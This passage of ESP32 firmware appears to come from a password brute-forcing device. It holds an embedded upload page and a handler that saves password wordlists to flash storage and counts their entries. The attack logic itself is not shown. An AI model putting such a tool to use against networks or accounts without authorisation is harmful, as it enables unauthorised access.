        statusDiv.innerHTML = '<span class="error">❌ Please select a file</span>';
        return;
      }
      
      statusDiv.innerHTML = '⏳ Uploading...';
      
      try {
        const res = await fetch('/upload', { method: 'POST', body: formData });
        const text = await res.text();
        if (res.ok) {
          statusDiv.innerHTML = '<span class="success">✅ ' + text + '</span>';
          statusDiv.innerHTML += '<br><span class="success">📊 Use OLED to manage wordlists</span>';
        } else {
          statusDiv.innerHTML = '<span class="error">❌ Upload failed: ' + text + '</span>';
        }
      } catch (err) {
        statusDiv.innerHTML = '<span class="error">❌ Error: ' + err.message + '</span>';
      }
      
      setTimeout(() => {
        fileInput.value = '';
        document.getElementById('fileName').textContent = 'No file selected';
      }, 3000);
    };
  </script>
</body>
</html>
)rawliteral";
    bruteServer.send(200, "text/html", html);
  });

  bruteServer.on("/upload", HTTP_POST, []() {
    bruteServer.send(200, "text/plain", "Wordlist uploaded successfully!");
  }, handleBruteUpload);
}

// ============= UPLOAD HANDLER =============
void handleBruteUpload() {
  HTTPUpload& upload = bruteServer.upload();
  static String filename;
  static File uploadFile;
  
  if (!SPIFFS.begin(true)) {
    Serial.println("❌ Cannot upload - SPIFFS not mounted");
    return;
  }
  
  String timestamp;
  
  switch (upload.status) {
    case UPLOAD_FILE_START: {
      timestamp = String(millis());
      filename = "/wordlist_" + timestamp + ".txt";
      
      if (SPIFFS.exists(filename)) {
        SPIFFS.remove(filename);
        Serial.printf("🗑️ Removed old file: %s\n", filename.c_str());
      }
      
      Serial.printf("📤 Upload started: %s\n", filename.c_str());
      status = "Uploading...";
      
      uploadFile = SPIFFS.open(filename, FILE_WRITE);
      if (!uploadFile) {
        Serial.println("❌ Failed to create file");
        status = "Create failed!";
      } else {
        Serial.println("✅ File created successfully");
      }
      break;
    }
      
    case UPLOAD_FILE_WRITE: {
      if (uploadFile) {
        size_t written = uploadFile.write(upload.buf, upload.currentSize);
        if (written != upload.currentSize) {
          Serial.printf("⚠️ Partial write: %d/%d bytes\n", written, upload.currentSize);
        }
      }
      break;
    }
      
    case UPLOAD_FILE_END: {
      if (uploadFile) {
        uploadFile.close();
        Serial.printf("📤 Upload complete: %s\n", filename.c_str());
        
        if (SPIFFS.exists(filename)) {
          File file = SPIFFS.open(filename, "r");
          if (file) {
            size_t size = file.size();
            int lines = 0;
            while (file.available()) {
              String line = file.readStringUntil('\n');
              line.replace("\r", "");
              line.trim();
              if (line.length() > 0) {
                lines++;
              }
            }
            file.close();
            
            String displayName = filename.substring(1);
            Serial.printf("✅ Uploaded: %s (Size: %d bytes, Passwords: %d)\n", displayName.c_str(), size, lines);
            status = "Uploaded: " + displayName + " (" + String(lines) + " pwds)";
            
            scanWordlists();
          } else {
            status = "Upload failed!";
            Serial.println("❌ Upload failed - cannot open saved file");
          }
        } else {
          status = "Upload failed!";
          Serial.println("❌ Upload failed - file not saved");
        }
      } else {
        status = "Upload failed!";
        Serial.println("❌ Upload failed - no file handle");
      }
      break;
    }
      
    case UPLOAD_FILE_ABORTED: {
      if (uploadFile) {
        uploadFile.close();
        Serial.println("⚠️ Upload aborted");
      }
      status = "Upload aborted!";
      break;
    }
      
    default: {
      break;
    }
  }
}